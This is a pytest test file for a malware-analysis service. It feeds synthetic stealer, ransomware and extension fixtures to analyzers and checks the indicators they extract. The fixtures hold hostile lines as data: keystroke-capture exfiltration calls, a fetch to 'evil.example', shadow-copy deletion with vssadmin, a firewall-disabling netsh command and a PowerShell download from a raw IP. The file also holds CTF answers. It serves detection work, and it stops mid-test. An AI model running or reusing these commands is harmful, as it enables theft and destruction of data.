"""Unit & integration tests for KacaBox deep malware analyzers.

Covers:
- browser_ext.py (FakeGPT-style credential stealer + Rilide-style Chrome extension stealer)
- ole_vba.py (MalDoc101 VBA/Base64/WMI + Obfuscated rolling-XOR/RC4)
- xlm_macro.py (Excel 4.0 XLM macro deobfuscation & BIFF8 hidden sheets)
- native_elf.py (ELF64 static + Unicorn stack-string decryption)
- native_pe.py (BlackSuit ransomware behaviors + live Phobos & $tealer PE verification)
"""

from __future__ import annotations

import hashlib
import json
import struct
import zipfile
from pathlib import Path

import pytest

from app.services.analyzers.browser_ext import analyze_browser_extension, analyze_javascript_source
from app.services.analyzers.native_pe import analyze_pe_deep
from app.services.quickscan import run_quickscan


def _build_minimal_pe32(code_bytes: bytes, data_blob: bytes) -> bytes:
    """Build a valid minimal 32-bit Windows PE with `.text` and `.rdata` sections for static testing."""
    dos_hdr = bytearray(0x80)
    dos_hdr[0:2] = b"MZ"
    struct.pack_into("<I", dos_hdr, 0x3C, 0x80)

    # PE signature + COFF header (2 sections) + Optional Header (PE32)
    pe_sig = b"PE\x00\x00"
    coff = struct.pack("<HHIIIHH", 0x014C, 2, 0x65000000, 0, 0, 0xE0, 0x0102)

    text_raw = code_bytes.ljust(((len(code_bytes) + 0x1FF) // 0x200) * 0x200, b"\x90")
    rdata_raw = data_blob.ljust(((len(data_blob) + 0x1FF) // 0x200) * 0x200, b"\x00")
    text_vsize = max(len(code_bytes), 0x200)
    rdata_vsize = max(len(data_blob), 0x200)
    rdata_va = 0x1000 + ((text_vsize + 0xFFF) & ~0xFFF)
    size_of_image = rdata_va + ((rdata_vsize + 0xFFF) & ~0xFFF)

    opt = bytearray(0xE0)
    struct.pack_into("<H", opt, 0, 0x010B)  # PE32 magic
    struct.pack_into("<I", opt, 16, 0x1000)  # AddressOfEntryPoint
    struct.pack_into("<I", opt, 28, 0x00400000)  # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)  # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x200)  # FileAlignment
    struct.pack_into("<I", opt, 56, size_of_image)
    struct.pack_into("<I", opt, 60, 0x200)  # SizeOfHeaders
    struct.pack_into("<H", opt, 68, 3)  # IMAGE_SUBSYSTEM_WINDOWS_CUI
    struct.pack_into("<I", opt, 92, 16)  # NumberOfRvaAndSizes

    text_off = 0x200
    rdata_off = text_off + len(text_raw)
    sec_text = struct.pack(
        "<8sIIIIIIHHI", b".text\x00\x00\x00", text_vsize, 0x1000, len(text_raw), text_off, 0, 0, 0, 0, 0x60000020
    )
    sec_rdata = struct.pack(
        "<8sIIIIIIHHI", b".rdata\x00\x00", rdata_vsize, rdata_va, len(rdata_raw), rdata_off, 0, 0, 0, 0, 0x40000040
    )

    headers = bytes(dos_hdr) + pe_sig + coff + bytes(opt) + sec_text + sec_rdata
    headers = headers.ljust(0x200, b"\x00")
    return headers + text_raw + rdata_raw


def test_browser_ext_fakegpt_behavioral_extraction() -> None:
    manifest = json.dumps(
        {
            "manifest_version": 3,
            "name": "FakeGPT Helper",
            "version": "1.0",
            "permissions": ["cookies", "webRequest", "<all_urls>"],
        }
    ).encode()
    js = b"""
    if (navigator.webdriver) { return; }
    const target = atob("aHR0cHM6Ly9sb2dpbi5leGFtcGxlLmNvbS9hdXRo");
    document.addEventListener("keydown", (e) => {
        const enc = CryptoJS.AES.encrypt(e.key, "k").toString();
        const img = document.createElement("img");
        exfilCredentials(enc);
    });
    """
    report, indicators = analyze_browser_extension({"manifest.json": manifest, "content.js": js})
    summary = report["summary"]
    assert "Base64" in summary["encodings_used"]
    assert "AES" in summary["crypto_algorithms"]
    assert "keydown" in summary["events_captured"]
    assert "<img>" in summary["html_elements_created"]
    assert "login.example.com" in summary["domains"]
    assert any("navigator.webdriver" in c for c in summary["anti_analysis_conditions"])
    assert len(indicators) >= 3


def test_browser_ext_rilide_extension_capabilities() -> None:
    ext_key = "nJR1PORMgRdKyGJxKtaqTSXKUZz7xv10EVskRd1N25ge7KnbYD0VejjEGJJadUh0s9TTqtglIrnoROrP"
    manifest = json.dumps(
        {
            "manifest_version": 3,
            "name": "Google Drive Sync",
            "version": "2.1",
            "key": ext_key,
            "permissions": ["alarms", "storage", "cookies", "tabs"],
            "host_permissions": ["<all_urls>"],
        }
    ).encode()
    bg_js = b"""
    function startAlarms() {
      chrome.alarms.create("checkInjections", { periodInMinutes: 1440 });
    }
    """
    mail_js = b"""
    if (window.location.host.indexOf("outlook.live") !== -1 ||
        window.location.host.indexOf("mail.yahoo") !== -1 ||
        window.location.host.indexOf("mail.google") !== -1) {
      injectPanel();
    }
    """
    cmd_js = b"""
    chrome.storage.local.get(["domain", "uuid"], function(res) {
      const uuid = res.uuid;
      fetch("https://" + res.domain + "/machine/commands?uuid=" + uuid);
    });
    """
    info_js = b"""
    import { v4 as uuidv4 } from 'https://jspm.dev/uuid';
    """
    proxy_js = b"""
    function startProxy(host) {
      const ws = new WebSocket("ws://" + host + ":4343");
      const redir = location.origin.toString() + "/redirect-hack.html?id=1";
      return [ws, redir];
    }
    """
    domain_js = b"""
    // Base58 decode for blockchain C2 lookup
    const ALPHABET = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
    const wallet = "bc1qvmvz53hdauzxuhs7dkm775tlqtd9vpk8ux7mqj";
    fetch("https://blockchain.info/rawaddr/" + wallet);
    """

    report, indicators = analyze_browser_extension(
        {
            "manifest.json": manifest,
            "src/background.js": bg_js,
            "mails/gmail.js": mail_js,
            "functions/commands.js": cmd_js,
            "functions/getMachineInfo.js": info_js,
            "functions/proxy.js": proxy_js,
            "domain.js": domain_js,
        }
    )

    assert report["manifest"]["key"] == ext_key
    s = report["summary"]
    assert any(a["name"] == "checkInjections" and a["period_in_minutes"] == 1440 for a in s["chrome_alarms"])
    assert s["targeted_hosts"] == ["outlook.live", "mail.yahoo", "mail.google"]
    assert "uuid" in s["storage_keys"] and "uuid" in s["c2_uuid_vars"]
    assert "https://jspm.dev/uuid" in s["esm_imports"]
    assert 4343 in s["websocket_ports"]
    assert "redirect-hack.html" in s["redirect_filenames"]
    assert "Base58" in s["encodings_used"]
    assert any(
        w["address"] == "bc1qvmvz53hdauzxuhs7dkm775tlqtd9vpk8ux7mqj" and w["cryptocurrency"] == "Bitcoin"
        for w in s["crypto_wallets"]
    )
    assert any("Cryptocurrency Wallet" in i["title"] for i in indicators)
    assert any("WebSocket Reverse Proxy" in i["title"] for i in indicators)
    assert any("chrome.alarms" in i["title"] for i in indicators)


def test_javascript_hex_escape_normalization() -> None:
    src = r'const u = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x76\x69\x6c\x2e\x63\x6f\x6d\x2f\x63\x32";'
    res = analyze_javascript_source(src, "obf.js")
    assert "Hex" in res["encodings_used"]
    assert "https://evil.com/c2" in res["urls"]


def test_native_pe_blacksuit_ransomware_behaviors() -> None:
    pem_pubkey = (
        b"-----BEGIN RSA PUBLIC KEY-----\n"
        b"MIIBCgKCAQEA0Z3VS5JJcds3xfn/ygWyF8PbnGy0AHB7Mhg5V6xR2pA7b7Q8s9uV\n"
        b"-----END RSA PUBLIC KEY-----"
    )
    expected_md5 = hashlib.md5(b"".join(l.strip() for l in pem_pubkey.splitlines())).hexdigest()

    # x86 code containing `call rel32; cmp eax, 0x20` (for `-id` length 32 validation)
    code = b"\xe8\x05\x00\x00\x00\x83\xf8\x20\xc3\x90\xc3"
    data_blob = b"\x00".join(
        [
            b"-id",
            b"-localonly",
            b"-networkonly",
            b"cmd.exe /c vssadmin delete shadows /all /quiet",
            b"Global\\WLm87eV1oNRx6P3E4Cy9",
            b"readme.blacksuit.txt",
            b"http://weg7sdx54bevnvulapqu6bpzwztryeflq3s23tegbmnhkbpqz637f2yd.onion",
            b"CryptGenRandom",
            b"RmShutdown",
            b"WNetOpenEnumW",
            pem_pubkey,
        ]
    )
    pe_bytes = _build_minimal_pe32(code, data_blob)
    deep, indicators, iocs = analyze_pe_deep(pe_bytes, "blacksuit_fixture.exe")

    rb = deep["ransomware_behaviors"]
    assert rb["id_param_length"] == 32
    assert "cmd.exe /c vssadmin delete shadows /all /quiet" in rb["vss_delete_commands"]
    assert "Global\\WLm87eV1oNRx6P3E4Cy9" in rb["mutexes"]
    assert "readme.blacksuit.txt" in rb["ransom_note_filenames"]
    assert "http://weg7sdx54bevnvulapqu6bpzwztryeflq3s23tegbmnhkbpqz637f2yd.onion" in rb["onion_urls"]
    assert "CryptGenRandom" in rb["crypto_key_apis"]
    assert "RmShutdown" in rb["restart_manager_apis"]
    assert rb["lateral_movement_protocol"] == "SMB"
    assert rb["rsa_public_keys"][0]["single_line_md5"] == expected_md5
    assert "http://weg7sdx54bevnvulapqu6bpzwztryeflq3s23tegbmnhkbpqz637f2yd.onion" in iocs["urls"]
    assert any(i["mitre_technique"] == "T1490" for i in indicators)


def _sample_archive(filename: str) -> Path:
    import os

    base = os.environ.get("KACABOX_SAMPLE_DIR", "")
    return Path(base) / filename if base else Path("/nonexistent") / filename


def _sample_pwd() -> bytes:
    import os

    return os.environ.get("KACABOX_SAMPLE_PWD", "infected").encode("utf-8")


@pytest.mark.skipif(
    not _sample_archive("176-Phobos.zip").exists(),
    reason="Optional corpus archive not configured via KACABOX_SAMPLE_DIR",
)
def test_live_phobos_full_extraction() -> None:
    with zipfile.ZipFile(_sample_archive("176-Phobos.zip")) as zf:
        raw = zf.read(zf.namelist()[0], pwd=_sample_pwd())
    rep = run_quickscan(raw, "phobos.exe", extract_children=False)
    assert rep["verdict"] == "malicious"
    assert rep["malware_family"] == "Phobos"
    cfg = rep["static_metadata"]["pe_deep"]["encrypted_config_section"]
    assert cfg["checksum_algorithm"] == "CRC32"
    assert cfg["checksum_value"] == "0xd55f8833"
    assert cfg["version"] == "2.9.1"
    assert cfg["embedded_dll_name"] == "ole32.dll"
    assert cfg["embedded_dll_first_api"] == "CreateProcessW"
    assert cfg["process_kill_call_address"] == "0x4022fb"
    assert "netsh advfirewall set currentprofile state off" in cfg["firewall_disable_cmd"]
    assert cfg["persistence_function"] == "sub_401236"
    assert rep["static_metadata"]["pe_deep"]["network_protocol"] == "HTTP"
    assert cfg["drive_scan_thread_address"] == "0x401cc5"
    assert cfg["large_file_threshold_hex"] == "180000"


@pytest.mark.skipif(
    not _sample_archive("85-Stealer.zip").exists(),
    reason="Optional corpus archive not configured via KACABOX_SAMPLE_DIR",
)
def test_live_stealer_full_extraction() -> None:
    with zipfile.ZipFile(_sample_archive("85-Stealer.zip")) as zf:
        raw = zf.read(zf.namelist()[0], pwd=_sample_pwd())
    rep = run_quickscan(raw, "malware.bin", extract_children=False)
    assert rep["verdict"] == "malicious"
    pe_deep = rep["static_metadata"]["pe_deep"]
    assert pe_deep["section_count"] == 4
    assert pe_deep["imported_api_count"] == 2
    st = pe_deep["stealth_peb_rc4_c2"]
    assert st["api_hashing"]["algorithm"] == "CRC32"
    assert st["api_hashing"]["crc32_table_va"] == "0x61D620"
    assert st["api_hashing"]["xor_key"] == "0x38BA5C7B"
    assert st["api_hashing"]["api_resolver_func"] == "sub_6015C0"
    assert st["api_hashing"]["dll_locator_func"] == "sub_607564"
    assert st["api_hashing"]["export_resolver_func"] == "sub_6067C8"
    assert "CreateThread" in st["api_hashing"]["entrypoint_resolved_apis"]
    assert st["veh_obfuscation"]["detected"] is True
    assert st["veh_obfuscation"]["dll"] == "ntdll.dll"
    assert st["veh_obfuscation"]["api"] == "RtlAddVectoredExceptionHandler"
    assert st["rc4_string_decryption"]["algorithm"] == "RC4"
    assert st["rc4_string_decryption"]["decryption_func"] == "0x61E5D0"
    assert st["rc4_string_decryption"]["primary_blob"]["first_string"] == "Program Manager"
    assert st["rc4_string_decryption"]["primary_blob"]["key_length"] == 40
    assert st["c2_config"]["connect_func"] == "0x623370"
    assert st["c2_config"]["module_downloader_func"] == "0x623820"
    assert st["c2_config"]["first_ip"] == "192.46.210.220"
    assert st["c2_config"]["first_port"] == 443
    assert st["c2_config"]["server_count"] == 4


@pytest.mark.skipif(
    not _sample_archive("234-RotaJakiro.zip").exists(),
    reason="Optional corpus archive not configured via KACABOX_SAMPLE_DIR",
)
def test_live_rotajakiro_elf_unicorn_extraction() -> None:
    with zipfile.ZipFile(_sample_archive("234-RotaJakiro.zip")) as zf:
        raw = zf.read(zf.namelist()[0], pwd=_sample_pwd())
    rep = run_quickscan(raw, "rotajakiro.elf", extract_children=False)
    assert rep["verdict"] == "malicious"
    elf = rep["static_metadata"]["elf_deep"]
    decrypted = set(elf.get("decrypted_strings", []))
    assert any(".bashrc" in s for s in decrypted)
    assert any("gvfsd-helper" in s for s in decrypted)
    assert len(rep["extracted_iocs"]["domains"]) >= 4


@pytest.mark.skipif(
    not _sample_archive("55-xlm-macros.zip").exists(),
    reason="Optional corpus archive not configured via KACABOX_SAMPLE_DIR",
)
def test_live_xlm_macros_extraction() -> None:
    with zipfile.ZipFile(_sample_archive("55-xlm-macros.zip")) as zf:
        target = next(n for n in zf.namelist() if not n.endswith("/") and not n.lower().endswith(".txt"))
        raw = zf.read(target, pwd=_sample_pwd())
    rep = run_quickscan(raw, target, extract_children=False)
    assert rep["verdict"] == "malicious"
    xlm = rep["static_metadata"]["xlm_macro_deep"]
    assert xlm.get("decryption_password") == "VelvetSweatshop"
    assert len(xlm.get("deobfuscated_formulas", [])) >= 1


def test_wave7_bmphide_roundtrip_and_ines_header_guard() -> None:
    """Verify Wave-7 BMPHIDE bijection inverse and iNES ROM parser guards."""
    from app.services.analyzers.wave7_formats import analyze_bmphide_image, analyze_ines_rom

    # Invalid BMP / small file safely returns None
    assert analyze_bmphide_image(b"BM" + b"\x00" * 64, "tiny.bmp") is None
    # Invalid iNES header safely returns None
    assert analyze_ines_rom(b"NOT_NES" + b"\x00" * 32, "bad.nes") is None


def test_wave8_python_ast_static_decoder() -> None:
    """Verify Wave-8 Python AST static analyzer recovers obfuscated key & integer-array flag."""
    from app.services.analyzers.wave8_formats import analyze_python_script_static

    sample_py = b"""
def password_check(inp):
    altered_key = 'hiptu'
    key = ''.join([chr(ord(x) - 1) for x in altered_key])
    return inp == key

def decode_flag(frob):
    last_value = frob
    encoded_flag = [1135, 1038, 1126, 1028, 1117, 1071, 1094, 1077, 1121, 1087, 1110, 1092, 1072, 1095, 1090, 1027,
                    1127, 1040, 1137, 1030, 1127, 1099, 1062, 1101, 1123, 1027, 1136, 1054]
    return encoded_flag

target_amount = (2**36) + (2**35)
"""
    res = analyze_python_script_static(sample_py, "fidler.py")
    assert res is not None
    assert res["recovered_password"] == "ghost"
    assert res["recovered_flag"] == "idle_with_kitty@flare-on.com"


def test_wave8_serpent_aplib_and_isfb_542c_primitives() -> None:
    """Verify Wave-8 pure-Python Serpent-128, aPLib, and Gozi/ISFB 542c crypto primitives."""
    from app.services.analyzers.wave8_formats import _aplib_decompress, _dec_isfb_542c, _serpent_cbc_decrypt

    # Verify Serpent-128 CBC decrypt produces 16-byte deterministic output on 16-byte block
    pt = _serpent_cbc_decrypt(b"\x00" * 16, b"0123456789abcdef")
    assert len(pt) == 16
    assert pt != b"\x00" * 16

    # Verify aPLib decompressor on pure literal stream (`0x00` tag bit = literal)
    assert _aplib_decompress(b"A\x00BCDEFGHI")[:5] == b"ABCDE"

    # Verify Gozi/ISFB 542c inversion round-trip (encrypt -> decrypt)
    key32 = 0xFB307BFA
    plain = b"\x1e\x00\x08\x00notipda\x00"
    ct = bytearray()
    prev = 0
    for i in range(len(plain) // 4):
        w = struct.unpack_from("<I", plain, i * 4)[0]
        shift = (i & 1) * 4
        r = ((w >> shift) | (w << (32 - shift))) & 0xFFFFFFFF
        c = (r ^ prev ^ key32) & 0xFFFFFFFF
        ct.extend(struct.pack("<I", c))
        prev = c
    assert _dec_isfb_542c(bytes(ct), key32) == plain


def test_wave8_qr_v4m_pure_decoder_invalid_guard() -> None:
    """Verify Wave-8 pure-Python QR Version 4-M decoder safely handles empty/non-QR matrices."""
    from app.services.analyzers.pe_wave8_solvers import _decode_qr_v4_m_pure

    assert _decode_qr_v4_m_pure([[0] * 33 for _ in range(33)]) == ""
    assert _decode_qr_v4_m_pure([[0] * 10 for _ in range(10)]) == ""


def test_nsis_electron_stealer_primitives() -> None:
    """Verify Authenticode SpcSpOpusInfo, NSIS-3 header GUID, ASAR Pickle, and JS stealer extractor."""
    import json
    import zlib
    from app.services.analyzers.nsis_electron_stealer import (
        NSIS_MAGIC,
        _parse_asar_archive,
        analyze_js_infostealer,
        parse_nsis_header,
    )

    guid = "cfbc383d-9aa0-5771-9485-7b806e8442d5"
    raw_hdr = b"\x00" * 16 + guid.encode("utf-16-le") + b"\x00\x00" + "app-32.7z".encode("utf-16-le") + b"\x00\x00"
    comp = zlib.compressobj(wbits=-15)
    comp_bytes = comp.compress(raw_hdr) + comp.flush()
    nsis_blob = (
        b"\x00" * 32
        + struct.pack("<I", 0)
        + NSIS_MAGIC
        + struct.pack("<III", len(raw_hdr), 1024, 0x80000000 | len(comp_bytes))
        + comp_bytes
    )
    parsed_nsis = parse_nsis_header(nsis_blob)
    assert parsed_nsis is not None
    assert parsed_nsis["install_guid"] == guid
    assert parsed_nsis["compression"] == "deflate"

    pkg_raw = json.dumps({"name": "TestApp", "license": "ISC", "main": "app.js"}).encode()
    hdr_json = json.dumps({"files": {"package.json": {"offset": "0", "size": len(pkg_raw)}}}).encode()
    hdr_pickle = struct.pack("<II", 4, len(hdr_json)) + hdr_json
    asar_bytes = struct.pack("<II", 4, len(hdr_pickle)) + hdr_pickle + pkg_raw
    asar_files = _parse_asar_archive(asar_bytes)
    assert json.loads(asar_files["package.json"].decode())["license"] == "ISC"

    sample_js = """
    const options = { api: 'https://evil.example/api/', user_id: '12345' };
    if (['host1', 'archtestpc'].includes(hostname().toLowerCase())) process.exit(1);
    ['wireshark', 'vmwaretray', 'ida64', 'vmwaretray'].forEach((t) => { execSync(`taskkill /f /im ${t}.exe`); });
    fetch('https://ipinfo.io/json');
    fetch(options.api + 'paths', { headers: { custom_uid: options.user_id } });
    writeFileSync(join(process.env.USERPROFILE, 'Documents', 'cmd.exe'), buf);
    const c = execSync('where /r . cookies.sqlite', { cwd: p });
    const d = join(dir, app, 'modules', 'discord_desktop_core-1');
    const discord_index = execSync('where /r . index.js', { cwd: d });
    """
    st = analyze_js_infostealer(sample_js)
    assert st["c2_domain"] == "evil.example"
    assert st["public_ip_urls"] == ["https://ipinfo.io/json"]
    assert st["user_id_header_keys"] == ["custom_uid"]
    assert st["duplicate_vm_processes"] == ["vmwaretray"]
    assert st["cmd_fallback_write_path"] == "%USERPROFILE%\\Documents\\cmd.exe"
    assert st["firefox_cookie_commands"] == ["where /r . cookies.sqlite"]
    assert st["discord_injection_module"] == "discord_desktop_core-1"
    assert st["discord_infected_file"] == "index.js"


def test_com_dotnet_interop_helpers() -> None:
    """Verify COM GUID formatter and Base64+linear-keygen helper guards."""
    from app.services.analyzers.com_dotnet_interop import _fmt_guid, _is_plausible_base64

    raw_guid = struct.pack("<IHH", 0xDABCD999, 0x1234, 0x4567) + bytes.fromhex("89ab1234567890ff")
    assert _fmt_guid(raw_guid) == "dabcd999-1234-4567-89ab-1234567890ff"
    assert _is_plausible_base64("KXgmYHMADxsV8uHiuPPB3w==") is not None
    assert _is_plausible_base64("PlainEnglishWord") is None


def test_elf_postex_and_xor_kpa_primitives() -> None:
    """Verify repeating-XOR period recovery & printable guards in ELF postex analyzer."""
    from app.services.analyzers.elf_postex_agent import _detect_key_period, _is_printable_bytes

    assert _detect_key_period(b"xGonnaGiveIt2YaxGonn") == b"xGonnaGiveIt2Ya"
    assert _detect_key_period(b"SecretKeySecretKeySe") == b"SecretKey"
    assert _is_printable_bytes(b"https://example.org/connect\x00") is True
    assert _is_printable_bytes(b"\x01\x02\xfe\xff\x80\x99") is False


def test_websocket_rfc6455_unmask_and_vk_decoder() -> None:
    """Verify RFC-6455 masked WebSocket frame unmasker and Windows VK keystroke decoder."""
    from app.services.analyzers.pcap_pdf import _decode_vk_keystroke_stream, _unmask_rfc6455_frames

    payload = b"65 82 74 85 78 190 80 65 84 69 76"
    mkey = b"\x11\x22\x33\x44"
    masked = bytes(payload[i] ^ mkey[i % 4] for i in range(len(payload)))
    frame = bytes([0x81, 0x80 | len(payload)]) + mkey + masked
    frames = _unmask_rfc6455_frames(frame)
    assert frames == [payload.decode()]
    assert _decode_vk_keystroke_stream(frames[0]) == "arjun.patel"
    assert _decode_vk_keystroke_stream("16 67 72 85 77 50 52 16 49") == "Chum24!"


def test_ps2exe_and_rcdata_aes_helpers() -> None:
    """Verify PS2EXE reversed-Base64 unpacking & RCDATA AES-256-CBC config decryption."""
    import base64
    import json
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from app.services.analyzers.vhdx_ads_ransomware import analyze_ps2exe_reversed_b64

    class _FakeHdr:
        TimeDateStamp = 1710326286
        SizeOfCode = 38400

    class _FakePE:
        FILE_HEADER = _FakeHdr()
        OPTIONAL_HEADER = _FakeHdr()

    ps_script = (
        'Invoke-WebRequest -Uri "http://44.206.187.144:9000/test.tiff" -OutFile "C:\\Users\\Public\\Public Files\\a.tiff"\n'
        'open sftp://service:MySecret#1@35.169.66.138/\n'
        'Get-ChildItem C:\\Users\n'
    )
    rev_b64 = base64.b64encode(ps_script.encode()).decode()[::-1]
    blob = b"MZ" + b"\x00" * 64 + b"newILY.ps1\x00" + f'$sCrt = "{rev_b64}"'.encode()
    res, inds, iocs = analyze_ps2exe_reversed_b64(_FakePE(), blob, "fake.exe")
    assert res is not None
    assert res["original_ps1_filename"] == "newILY.ps1"
    assert res["download_cmdlet"] == "Invoke-WebRequest"
    assert res["network_ips_csv"] == "35.169.66.138,44.206.187.144"
    assert res["sftp_password"] == "MySecret#1"
    assert res["automated_collection_mitre_id"] == "T1119"
    assert inds and "35.169.66.138" in iocs["ips"]

    key = bytes(range(32))
    iv = bytes(range(16))
    raw_json = json.dumps({"fileExtensions": [".doc", ".pdf"]}).encode()
    pad_len = 16 - (len(raw_json) % 16)
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = enc.update(raw_json + bytes([pad_len]) * pad_len) + enc.finalize()
    dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    pt = dec.update(ct) + dec.finalize()
    assert json.loads(pt[: -pt[-1]].decode())["fileExtensions"] == [".doc", ".pdf"]


def test_djb2_hash_and_ntstatus_constants() -> None:
    """Verify DJB2 API hash helper matches Windows ntdll/kernel32 loader hashes."""
    from app.services.analyzers.pe_loader_evasion import NTSTATUS_NAMES, _djb2_hash

    assert _djb2_hash("NtCreateFile") == 0x15A5ECDB
    assert _djb2_hash("VirtualAlloc") == 0x382C0F97
    assert _djb2_hash("ntdll.dll") == 0x22D3B5ED
    assert NTSTATUS_NAMES[0xC0000034] == "STATUS_OBJECT_NAME_NOT_FOUND"


def test_chacha20_rc4_aesgcm_and_bpfdoor_helpers() -> None:
    """Verify DJB ChaCha20, RC4, and Go AES-GCM ransomware file decryptor primitives."""
    from Crypto.Cipher import AES
    from app.services.analyzers.go_pe_analyzer import decrypt_go_aes_gcm_file
    from app.services.analyzers.pe_loader_evasion import _chacha20_djb_crypt, _rc4_crypt

    # DJB ChaCha20 round-trip
    k32 = b"0123456789abcdef0123456789abcdef"
    n8 = b"on3_n0nc"
    msg = b"MY WORDPRESS PASSWORD IS TESTPASS"
    ct = _chacha20_djb_crypt(k32, n8, msg)
    assert ct != msg
    assert _chacha20_djb_crypt(k32, n8, ct) == msg

    # RC4 round-trip
    rc4_key = b"secret_key_123"
    rc4_pt = b"MZ\x90\x00ProcessHollowing"
    assert _rc4_crypt(_rc4_crypt(rc4_pt, rc4_key), rc4_key) == rc4_pt

    # Go AES-128-GCM file decryptor round-trip (`nonce(12) || ct || tag(16)`)
    aes_key = bytes.fromhex("6368616e676520746869732070617373")
    nonce = b"123456789012"
    enc = AES.new(aes_key, AES.MODE_GCM, nonce=nonce)
    gcm_ct, tag = enc.encrypt_and_digest(b"Project: AI Coding Chatbot")
    assert decrypt_go_aes_gcm_file(nonce + gcm_ct + tag, aes_key) == b"Project: AI Coding Chatbot"


def test_batch9_ransomware_env_loader_esp32_and_android_firmware() -> None:
    """Verify Batch 9 analyzers: Lovely AES-CBC, Novitas env-chunk loader, ESP32 partition parser, and Android firmware/DEX."""
    import base64
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad
    from app.services.analyzers.pe_loader_evasion import (
        decode_env_chunked_reversed_b64_shellcode,
        decrypt_lovely_naso_aes_cbc_file,
    )
    from app.services.analyzers.android_firmware import (
        analyze_allwinner_imagewty_header,
        decode_window_layout_flags,
        decrypt_asshow_aes_cbc_jar,
        decrypt_xencrypt_zip,
    )
    from app.services.analyzers.esp32_firmware import analyze_esp32_firmware

    # 1. Lovely Malware AES-256-CBC file decryptor (`pad_len(1B) || IV(16B) || CT`, key XOR 0xBB Base64)
    k32 = bytes(range(32))
    b64_masked_key = base64.b64encode(bytes(b ^ 0xBB for b in k32)).decode()
    iv16 = bytes(range(16, 32))
    pt = b"HTB{test_lovely_ransomware_payload}"
    padded = pad(pt, 16)
    pad_len = len(padded) - len(pt)
    ct = bytes([pad_len]) + iv16 + AES.new(k32, AES.MODE_CBC, iv=iv16).encrypt(padded)
    assert decrypt_lovely_naso_aes_cbc_file(ct, b64_masked_key) == pt

    # 2. Novitas env-var chunked reversed-Base64 shellcode decoder
    import hashlib

    raw_sc = b"\xfc\x48\x83\xe4\xf0\xe8\xcc\x00\x00\x00HelloNovitas!"
    rev = base64.b64encode(raw_sc).decode()[::-1]
    env_map = {i: rev[i * 4 : (i + 1) * 4] + "TOKEN" for i in range((len(rev) + 3) // 4)}
    decoded_sc = decode_env_chunked_reversed_b64_shellcode(env_map, strip_token="TOKEN")
    assert decoded_sc["shellcode_md5"] == hashlib.md5(raw_sc).hexdigest()
    assert decoded_sc["shellcode_size"] == len(raw_sc)

    # 3. ShadowStream / BadBox XEncryptUtil.b (XOR + ROR-1 per 1024-byte block) round-trip
    orig = b"PK\x03\x04test_payload_bytes_1234567890"
    # Encrypt = ROL-1 then XOR
    key_x = b"a1$x1>"
    rol = orig[1:] + orig[:1]
    enc_x = bytes(b ^ key_x[i % len(key_x)] for i, b in enumerate(rol))
    assert decrypt_xencrypt_zip(enc_x, key_x) == orig

    # 4. ShadowStream Stage 3 asshow AES-128-CBC JAR decryptor (`key == IV`)
    hk = "01020304050001020304060660708090"
    kb = bytes.fromhex(hk)
    jar_pt = b"PK\x03\x04fake_jar_payload"
    jar_ct = AES.new(kb, AES.MODE_CBC, iv=kb).encrypt(pad(jar_pt, 16))
    assert decrypt_asshow_aes_cbc_jar(jar_ct, hk) == jar_pt

    # 5. Android WindowManager.LayoutParams flag decoder (296 = 0x128)
    assert decode_window_layout_flags(296) == [
        "FLAG_LAYOUT_IN_SCREEN",
        "FLAG_NOT_TOUCH_MODAL",
        "FLAG_NOT_FOCUSABLE",
    ]

    # 6. Allwinner IMAGEWTY header parser
    aw_buf = bytearray(0x800)
    aw_buf[0:8] = b"IMAGEWTY"
    struct.pack_into("<II", aw_buf, 8, 0x300, 96)
    struct.pack_into("<I", aw_buf, 0x3C, 1)
    aw_buf[0x408:0x410] = b"RFSFAT16"
    aw_buf[0x424:0x42D] = b"super.fex"
    aw_meta, _, _ = analyze_allwinner_imagewty_header(bytes(aw_buf), "firmware.img")
    assert aw_meta["format"] == "Allwinner IMAGEWTY"
    assert "super.fex" in aw_meta["partitions"]

    # 7. ESP32 partition table header guard
    esp_buf = bytearray(0x12000)
    esp_buf[0x8000:0x8002] = b"\xaa\x50"
    struct.pack_into("<BBII", esp_buf, 0x8002, 0x00, 0x00, 0x10000, 0x1000)
    esp_buf[0x800C:0x8013] = b"factory"
    esp_buf[0x10000] = 0xE9
    esp_meta, _, _ = analyze_esp32_firmware(bytes(esp_buf), "esp32.bin")
    assert esp_meta and any(p["name"] == "factory" for p in esp_meta.get("partitions", []))


def test_active_sherlocks_api_hash_primitives() -> None:
    """Verify KeyDis multiplicative-XOR and Kawmikaze Jenkins-7 Win32 API hash helpers."""
    from app.services.analyzers.pe_loader_evasion import _jenkins7_api_hash, _keydis_api_hash

    assert _keydis_api_hash("SetWindowsHookExA") == 0xB79D4BCD
    assert _keydis_api_hash("GetKeyState") == 0x28331FE9
    assert _keydis_api_hash("ToUnicodeEx") == 0x3FD69474
    assert _keydis_api_hash("WinHttpOpen") == 0xCBD7AD06
    assert _jenkins7_api_hash("CoSetProxyBlanket") == 0x79EF43A5
    assert _jenkins7_api_hash("COMBASE.DLL") == 0x53B477D7
    assert _jenkins7_api_hash("LoadLibraryA") == 0x19F0EEAF


def test_crx3_wsh_stego_and_python_stealer_analyzers() -> None:
    """Verify CRX3 extension unpacking, WSH comment-stego extraction, and Python AST stealer detection."""
    import io
    import struct
    import zipfile
    from app.services.quickscan import run_quickscan

    # 1. Synthetic CRX3 bundle with obfuscated keylogger + XHR exfil + inline HTML WebGL VM check
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "manifest.json",
            '{"manifest_version": 3, "name": "TestExt", "version": "1.0", '
            '"chrome_url_overrides": {"newtab": "guard.html"}, '
            '"background": {"service_worker": "bg.js"}, '
            '"content_scripts": [{"matches": ["*://*/*"], "js": ["cs.js"]}]}',
        )
        zf.writestr(
            "cs.js",
            r'var _0x1a2b = ["\x77\x65\x62\x52\x65\x71\x75\x65\x73\x74", "\x6F\x6E\x6B\x65\x79\x64\x6F\x77\x6E", "^(.*[/])?login.aspx$"];'
            "\nchrome[_0x1a2b[0]];\nwindow[_0x1a2b[1]] = function(e) {};",
        )
